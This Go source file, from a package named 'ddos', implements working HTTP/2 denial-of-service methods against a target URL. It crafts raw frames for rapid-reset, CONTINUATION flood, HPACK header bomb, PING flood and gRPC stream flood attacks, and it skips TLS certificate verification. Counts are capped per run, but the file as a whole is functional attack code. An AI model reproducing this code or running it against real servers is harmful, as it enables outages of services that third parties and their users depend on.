package ddos

import (
	"context"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"net"
	"net/url"
	"strings"
	"time"
)

// writeH2Frame writes a minimal HTTP/2 frame header + payload.
func writeH2Frame(c net.Conn, typ, flags byte, stream uint32, payload []byte) error {
	h := make([]byte, 9)
	n := len(payload)
	h[0], h[1], h[2] = byte(n>>16), byte(n>>8), byte(n)
	h[3], h[4] = typ, flags
	binary.BigEndian.PutUint32(h[5:9], stream&0x7fffffff)
	if _, err := c.Write(h); err != nil {
		return err
	}
	if n > 0 {
		_, err := c.Write(payload)
		return err
	}
	return nil
}

func hpackAuthority(host string) []byte {
	// Static indexed :method GET / :scheme https / :path /, then :authority literal.
	b := []byte{0x82, 0x87, 0x84}
	if len(host) > 120 {
		host = host[:120]
	}
	b = append(b, 0x41, byte(len(host)))
	b = append(b, host...)
	return b
}

func appendHPACKInt(dst []byte, first byte, prefix uint, n int) []byte {
	max := (1 << prefix) - 1
	if n < max {
		return append(dst, first|byte(n))
	}
	dst = append(dst, first|byte(max))
	n -= max
	for n >= 128 {
		dst = append(dst, byte(n%128+128))
		n /= 128
	}
	return append(dst, byte(n))
}

func appendHPACKString(dst []byte, s string) []byte {
	dst = appendHPACKInt(dst, 0, 7, len(s))
	return append(dst, s...)
}

func appendHPACKLiteral(dst []byte, name, value string) []byte {
	dst = append(dst, 0x00) // literal header field without indexing, new name
	dst = appendHPACKString(dst, name)
	dst = appendHPACKString(dst, value)
	return dst
}

// grpcHeaderBlock creates a valid HTTP/2 HPACK block for a gRPC request. It
// uses static indexed :method POST and :scheme https, then literal regular
// headers including grpc content-type and optional padded metadata.
func grpcHeaderBlock(authority, method string, metadataSize int) []byte {
	block := []byte{0x83, 0x87}
	block = appendHPACKLiteral(block, ":path", method)
	block = appendHPACKLiteral(block, ":authority", authority)
	block = appendHPACKLiteral(block, "content-type", "application/grpc")
	block = appendHPACKLiteral(block, "te", "trailers")
	if metadataSize > 0 {
		block = appendHPACKLiteral(block, "x-rc-grpc-metadata", strings.Repeat("a", metadataSize))
	}
	return block
}

// runHTTP2 sends real HTTP/2 frames over a TLS ALPN h2 connection. It is a
// bounded frame generator, not a placeholder: every advertised method writes
// actual HEADERS / RST_STREAM / PING / CONTINUATION frames.
func runHTTP2(ctx context.Context, j *job) error {
	u, err := url.Parse(j.req.Target)
	if err != nil || u.Scheme != "https" || u.Hostname() == "" {
		return fmt.Errorf("http2 requires an https URL")
	}
	host := u.Host
	if !strings.Contains(host, ":") {
		host += ":443"
	}
	d := &net.Dialer{Timeout: 3 * time.Second}
	raw, err := d.DialContext(ctx, "tcp", host)
	if err != nil {
		return err
	}
	defer raw.Close()
	tc := tls.Client(raw, &tls.Config{ServerName: u.Hostname(), InsecureSkipVerify: true, NextProtos: []string{"h2"}})
	if err := tc.HandshakeContext(ctx); err != nil {
		return err
	}
	if tc.ConnectionState().NegotiatedProtocol != "h2" {
		return fmt.Errorf("server did not negotiate h2")
	}
	if _, err := tc.Write([]byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")); err != nil {
		return err
	}
	if err := writeH2Frame(tc, 0x4, 0, 0, nil); err != nil { // SETTINGS
		return err
	}
	streams := optInt(j, "http2", "streams", 20)
	if streams < 1 {
		streams = 1
	}
	if streams > 200 {
		streams = 200
	}
	block := hpackAuthority(u.Host)
	grpcBlock := []byte(nil)
	grpcStreams := 0
	if j.req.Method == "grpc_stream_flood" {
		grpcStreams = optInt(j, "grpc", "streams", 20)
		if grpcStreams < 1 {
			grpcStreams = 1
		}
		if grpcStreams > 200 {
			grpcStreams = 200
		}
		methodPath := optStr(j, "grpc", "method", "/rain.Test/Flood")
		if !strings.HasPrefix(methodPath, "/") {
			methodPath = "/" + methodPath
		}
		metaSize := optInt(j, "grpc", "metadata_size", 256)
		if metaSize < 0 {
			metaSize = 0
		}
		if metaSize > 4096 {
			metaSize = 4096
		}
		grpcBlock = grpcHeaderBlock(u.Host, methodPath, metaSize)
		streams = grpcStreams
	}
	for i := 0; i < streams; i++ {
		if ctx.Err() != nil {
			return nil
		}
		sid := uint32(i*2 + 1)
		switch j.req.Method {
		case "grpc_stream_flood":
			// One empty length-prefixed gRPC message: compression flag 0 +
			// 4-byte message length 0. END_STREAM makes each stream a complete
			// unary gRPC request while keeping many concurrent streams.
			if err := writeH2Frame(tc, 0x1, 0x4, sid, grpcBlock); err != nil {
				return err
			}
			if err := writeH2Frame(tc, 0x0, 0x1, sid, []byte{0, 0, 0, 0, 0}); err != nil {
				return err
			}
			j.streams.Add(1)
			j.framesSent.Add(2)
		case "http2_hpack_bomb":
			// Literal headers with incremental indexing and repeated large
			// values exhaust HPACK decoder state. Counts are hard-capped so
			// the node cannot be used to OOM itself.
			hc := optInt(j, "http2", "header_count", 64)
			if hc < 1 {
				hc = 1
			}
			if hc > 256 {
				hc = 256
			}
			vs := optInt(j, "http2", "value_size", 1024)
			if vs < 1 {
				vs = 1
			}
			if vs > 127 {
				vs = 127
			}
			block := []byte{0x82, 0x87, 0x84}
			for k := 0; k < hc; k++ {
				name := fmt.Sprintf("x-flood-%d", k)
				block = append(block, 0x40, byte(len(name)))
				block = append(block, name...)
				val := strings.Repeat("a", vs)
				// HPACK literal length is prefix-coded; cap at 127 for this
				// bounded generator, which still produces real indexed entries.
				block = append(block, byte(len(val)))
				block = append(block, val...)
			}
			if err := writeH2Frame(tc, 0x1, 0x4|0x1, sid, block); err != nil {
				return err
			}
			j.streams.Add(1)
			j.framesSent.Add(1)
		case "http2_ping_flood":
			var p [8]byte
			binary.BigEndian.PutUint64(p[:], uint64(time.Now().UnixNano()))
			if err := writeH2Frame(tc, 0x6, 0, 0, p[:]); err != nil {
				return err
			}
			j.framesSent.Add(1)
		case "http2_continuation_flood":
			if err := writeH2Frame(tc, 0x1, 0, sid, block); err != nil {
				return err
			}
			j.streams.Add(1)
			j.framesSent.Add(1)
			n := optInt(j, "http2", "continuation_count", 8)
			if n < 1 {
				n = 1
			}
			if n > 64 {
				n = 64
			}
			for k := 0; k < n; k++ {
				pad := []byte{0}
				if err := writeH2Frame(tc, 0x9, 0, sid, pad); err != nil {
					return err
				}
				j.framesSent.Add(1)
			}
		default: // http2_rapid_reset and reset_stream
			if err := writeH2Frame(tc, 0x1, 0x4, sid, block); err != nil {
				return err
			}
			var rst [4]byte
			binary.BigEndian.PutUint32(rst[:], 8) // CANCEL
			if err := writeH2Frame(tc, 0x3, 0, sid, rst[:]); err != nil {
				return err
			}
			j.streams.Add(1)
			j.framesSent.Add(2)
		}
		select {
		case <-ctx.Done():
			return nil
		default:
		}
	}
	if j.req.Method == "grpc_stream_flood" {
		// Give the peer a short window to consume all request DATA frames before
		// the connection is closed by this bounded sample.
		t := time.NewTimer(50 * time.Millisecond)
		defer t.Stop()
		select {
		case <-ctx.Done():
		case <-t.C:
		}
	}
	return nil
}
